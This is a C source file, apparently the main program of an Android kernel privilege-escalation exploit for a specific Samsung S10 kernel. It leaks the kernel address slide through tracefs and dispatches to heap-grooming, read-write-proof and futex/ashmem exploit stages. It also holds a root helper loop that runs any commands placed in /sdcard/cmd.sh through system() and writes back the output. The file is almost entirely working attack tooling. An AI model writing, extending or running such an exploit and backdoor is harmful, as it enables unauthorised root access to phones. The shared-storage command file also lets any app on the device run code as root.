#define _GNU_SOURCE
#include "util.h"
#include "koffsets.h"

#include <signal.h>
#include <sys/prctl.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/mman.h>

/* Native path is the supported Houdini exploit path. No embedded closed blob. */

int get_slide_from_tracefs(uint64_t *slide_out, int *ok_out);
int do_ashmem_open_probe(void);
int run_port(int argc, char **argv);

static int is_target_kernel(void) {
    char buf[512] = {0};
    int n = read_file("/proc/version", buf, sizeof(buf) - 1);
    if (n < 0) return 0;
    return strstr(buf, S10_KERNEL_RELEASE) != NULL;
}

static void usage(const char *argv0) {
    fprintf(stderr,
        "usage: %s phy 0 sx [--dry-run]\n"
        "       %s --check\n"
        "       %s --probe-slide\n"
        "       %s --probe-ashmem\n"
        "       %s --probe-cfg-rw\n"
        "       %s --probe-cfg-live\n"
        "       %s --probe-perf\n"
        "       %s --probe-page-candidate\n"
        "       %s --helper-only\n",
        argv0, argv0, argv0, argv0, argv0, argv0, argv0, argv0, argv0);
}

static void root_helper_loop(void) {
    const char *root_ok = "/sdcard/root_ok";
    const char *cmd = "/sdcard/cmd.sh";
    const char *out = "/sdcard/cmd.out";
    const char *done = "/sdcard/cmd.done";

    write_text(root_ok, "READY\n");
    logx("[+] helper ready (%s)", root_ok);

    for (;;) {
        if (access(cmd, R_OK) != 0) {
            sleep_ms(100);
            continue;
        }
        char buf[4096];
        int fd = open(cmd, O_RDONLY | O_CLOEXEC);
        if (fd < 0) { sleep_ms(100); continue; }
        ssize_t n = read(fd, buf, sizeof(buf) - 1);
        close(fd);
        if (n < 0) { sleep_ms(100); continue; }
        buf[n] = 0;
        while (n > 0 && (buf[n - 1] == '\n' || buf[n - 1] == '\r')) buf[--n] = 0;
        logx("[*] cmd: %s", buf[0] ? buf : "(empty)");

        char shell_cmd[8192];
        snprintf(shell_cmd, sizeof(shell_cmd),
                 "(%s) > %s 2>&1; rc=$?; echo __RC__=$rc >> %s; mv -f %s %s",
                 buf[0] ? buf : "true", out, out, cmd, done);
        int rc = system(shell_cmd);
        logx("[*] cmd rc=%d", rc);
        sleep_ms(100);
    }
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);

    if (argc == 2 && strcmp(argv[1], "--check") == 0) {
        printf("model_target=%s\nbuild_target=%s\nkernel_target=%s\n", S10_MODEL, S10_BUILD, S10_KERNEL_RELEASE);
        printf("kernel_match=%s\n", is_target_kernel() ? "yes" : "no");
        printf("uid=%ld euid=%ld pid=%ld\n", (long)getuid(), (long)geteuid(), (long)getpid());
        return 0;
    }

    if (argc == 2 && strcmp(argv[1], "--helper-only") == 0) {
        logx("[*] helper-only mode (no exploit)");
        root_helper_loop();
        return 0;
    }

    if (argc == 2 && strcmp(argv[1], "--probe-slide") == 0) {
        uint64_t slide = 0;
        int ok=0; int r = get_slide_from_tracefs(&slide, &ok);
        if (r == 0 && ok) {
            printf("slide=0x%llx runtime_text=0x%llx\n",
                   (unsigned long long)slide,
                   (unsigned long long)(LINK_STEXT + slide));
            return 0;
        }
        printf("slide_probe=failed\n");
        return 1;
    }

    if (argc == 2 && strcmp(argv[1], "--probe-ashmem") == 0) {
        return do_ashmem_open_probe();
    }

    if (argc == 2 && strcmp(argv[1], "--probe-cfg-rw") == 0) {
        /* Offline encode probe: needs slide for address formatting only. */
        uint64_t slide = 0; int ok = 0;
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) {
            fprintf(stderr, "slide unavailable\n");
            return 1;
        }
        extern int run_cfg_encode_probe(uint64_t slide);
        return run_cfg_encode_probe(slide);
    }

    if (argc == 2 && strcmp(argv[1], "--probe-cfg-live") == 0) {
        uint64_t slide = 0; int ok = 0;
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) {
            fprintf(stderr, "slide unavailable\n");
            return 1;
        }
        extern int run_cfg_name_live_probe(uint64_t slide);
        return run_cfg_name_live_probe(slide);
    }

    if (argc == 2 && strcmp(argv[1], "--probe-perf") == 0) {
        uint64_t slide = 0; int ok = 0;
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) {
            fprintf(stderr, "slide unavailable\n");
            return 1;
        }
        extern int run_perf_leak_probe(uint64_t slide);
        return run_perf_leak_probe(slide);
    }

    if (argc == 2 && strcmp(argv[1], "--probe-page-candidate") == 0) {
        uint64_t slide = 0; int ok = 0;
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) {
            fprintf(stderr, "slide unavailable\n");
            return 1;
        }
        extern int run_page_candidate_probe(uint64_t slide);
        return run_page_candidate_probe(slide);
    }

    if (argc == 2 && strcmp(argv[1], "--probe-phy-candidate") == 0) {
        uint64_t slide = 0; int ok = 0;
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) {
            fprintf(stderr, "slide unavailable\n");
            return 1;
        }
        extern int run_phy_candidate_probe(uint64_t slide);
        return run_phy_candidate_probe(slide);
    }

    if (argc == 2 && strcmp(argv[1], "--probe-perf-dump") == 0) {
        uint64_t slide = 0; int ok = 0;
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) {
            fprintf(stderr, "slide unavailable\n");
            return 1;
        }
        extern int run_perf_dump_probe(uint64_t slide);
        return run_perf_dump_probe(slide);
    }

    if (argc == 2 && strcmp(argv[1], "--probe-s10-candidate-validate") == 0) {
        uint64_t slide = 0; int ok = 0;
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) {
            fprintf(stderr, "slide unavailable\n");
            return 1;
        }
        extern int run_s10_candidate_validate(uint64_t slide);
        return run_s10_candidate_validate(slide);
    }

    if (argc == 2 && strcmp(argv[1], "--stage2-groom-setup-s10") == 0) {
        uint64_t slide = 0; int ok = 0;
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) { fprintf(stderr,"slide unavailable\n"); return 1; }
        extern int run_stage2_groom_setup_probe_s10(uint64_t slide);
        return run_stage2_groom_setup_probe_s10(slide);
    }

    if (argc >= 2 && strcmp(argv[1], "--stage2-slowf-prep-s10") == 0) {
        int armed = (argc >= 3 && strcmp(argv[2], "--i-accept-reboot-risk") == 0);
        extern int run_s10_slowf_trigger_prep(int armed);
        return run_s10_slowf_trigger_prep(armed);
    }

    if (argc >= 2 && strcmp(argv[1], "--stage2-page-prep-s10") == 0) {
        uint64_t slide = 0; int ok = 0;
        int armed = (argc >= 3 && strcmp(argv[2], "--i-accept-reboot-risk") == 0);
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) { fprintf(stderr,"slide unavailable\n"); return 1; }
        extern int run_s10_native_page_prep(uint64_t slide, int armed, uint64_t *page_base_out);
        uint64_t pb=0; int r = run_s10_native_page_prep(slide, armed, &pb);
        printf("page_base=0x%llx rc=%d\n", (unsigned long long)pb, r);
        return r;
    }

    if (argc >= 2 && strcmp(argv[1], "--stage2-groom-scan-s10") == 0) {
        uint64_t slide = 0; int ok = 0;
        int armed = (argc >= 3 && strcmp(argv[2], "--i-accept-reboot-risk") == 0);
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) { fprintf(stderr,"slide unavailable\n"); return 1; }
        extern int run_stage2_groom_scan_s10(uint64_t slide, int armed);
        return run_stage2_groom_scan_s10(slide, armed);
    }

    if (argc == 2 && strcmp(argv[1], "--stage2-groom-probe-s10") == 0) {
        uint64_t slide = 0; int ok = 0;
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) { fprintf(stderr,"slide unavailable\n"); return 1; }
        extern int run_stage2_groom_probe_s10(uint64_t slide);
        return run_stage2_groom_probe_s10(slide);
    }

    if (argc == 2 && strcmp(argv[1], "--stage2-rw-proof-s10") == 0) {
        uint64_t slide = 0; int ok = 0;
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) { fprintf(stderr,"slide unavailable\n"); return 1; }
        extern int run_stage2_rw_proof_s10(uint64_t slide);
        return run_stage2_rw_proof_s10(slide);
    }

    if (argc >= 4 && strcmp(argv[1], "phy") == 0 && strcmp(argv[3], "sx") == 0) {
        /* Native S10 phy route (open source port of the futex/ashmem chain). */
        uint64_t slide=0; int ok=0;
        if(get_slide_from_tracefs(&slide,&ok)!=0 || !ok){ fprintf(stderr,"[-] slide probe failed\n"); return 2; }
        extern int run_s10_phy(uint64_t slide);
        return run_s10_phy(slide);
    }

    usage(argv[0]);
    return 2;
}
